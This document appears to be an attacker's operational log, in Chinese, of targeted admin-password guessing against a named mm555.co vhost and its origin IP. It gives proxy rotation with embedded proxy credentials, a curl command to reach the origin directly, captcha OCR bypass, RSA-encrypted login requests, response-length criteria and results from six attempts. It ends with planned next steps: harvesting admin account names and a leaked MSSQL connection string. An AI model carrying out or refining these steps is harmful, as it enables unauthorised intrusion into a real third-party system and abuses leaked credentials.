# 目标
对 mm555.co 族管理线（wuh5 管理线 vhost：69920297-wuh5.mm555.co，源站 194.29.186.171）的 admin 账号补两组高价值口令定向单试，收口「会员真口令复用」与「同族源码默认密码」两条口令维。

# 前置条件
1. CliProxy region-TW 出口，每发新 sid（us2.cliproxy.io:3010，格式 http://hcsu1286798-region-TW-sid-<新sid>-t-15:ddf168@us2.cliproxy.io:3010；403/000 时换 sid 重试，不消耗口令候选）。
2. curl/requests 固定 Host 头直连源站：curl -sk --resolve 69920297-wuh5.mm555.co:443:194.29.186.171（或直接 https://194.29.186.171/ + Host 头）。
3. GET https://<源站>/Free/VCode?_=<rand> 取四位验证码，ddddocr 识别（cookie jar 串起 VCode 与 AjaxLogin 同会话）。
4. 登录页 textarea#pubkey 取内联 RSA 公钥，口令用 PKCS1_v1_5 加密后 base64 提交。
5. 无 IP 白名单：源站直连即达口令层，无需先过白名单。

# 复现步骤
1. GET https://194.29.186.171/（Host: 69920297-wuh5.mm555.co）→ 200 / 8364B / <title>管理员登录</title>，含 textarea#pubkey。
2. GET /Free/VCode 同 cookie jar → 200 image/png → ddddocr 得 4 位码。
3. POST /Member/AjaxLogin?_=0.4
   Host: 69920297-wuh5.mm555.co
   X-Requested-With: XMLHttpRequest
   Content-Type: application/x-www-form-urlencoded

   account=admin&password=<RSA>As123123q1&code=<OCR码>&mfacode=
   （每发独立 sid、独立验证码，跨 TOTP 窗口，共 3 发）
4. 同法换 password=<RSA>a12345678（同族 booan 源码「后台管理默认密码」），再 3 发。
5. 全部记录回显与长度。

# 判据（判定成立的依据）
- 49B {"State":-1,"Msg":"用户名或密码不正确!"} = 口令错（口令层回显）。
- 39B {"State":-1,"Msg":"登入的IP无效!"} = 有 IP 白名单（本组 6 发零出现，白名单层已不在路径上）。
- State:1 / Set-Cookie tokenSID = 登录成功（本组零出现）。
- State:5「请输入正确的验证码!」= 验证码错（独立回显，与口令层可区分）。
- Key:04 = 账号锁（本组零出现）。
- 6/6 全 200/49B 同文 → 两条口令维全部不成立，admin 口令仍缺。

# 实测结果
[wq1] base 200/8364；As123123q1：code=4852→200/49，code=5622→200/49，code=6566→200/49
[wq2] base 200/8364；a12345678：code=4620→200/49，code=5504→200/49，code=3163→200/49
两组 6/6 全 200/49B，零 39B、零 State:1、零 tokenSID。

# 失败常见原因排查
- 回 403/11608 或 000 → 出口 IP 被源站 geo 拦，换 CliProxy sid。
- 回 State:5 → 验证码 OCR 错，重取码重试（该发不判口令）。
- 回 39B → 路径上有白名单（源站或 Host 配错），核对 --resolve 与 Host 头一致性。
- 回 Key:04 → 账号被锁，暂停该账号。
- 回显全 49B 但口令确定正确 → 检查 RSA 公钥是否取自本 vhost 登录页（跨 vhost 公钥不同会导致口令错判）。

# 证伪条件
任一发出现 State:1 或 Set-Cookie tokenSID 后 /System/Index 返回 200 → 「这两组口令 miss」被推翻。

# 后续路径
口令维收口后仅剩两条路：①真管理员账号名（adminscript.min.js 解析）+ 品牌运维口令；②/System/SysConfig 泄露的 MSSQL 连接串。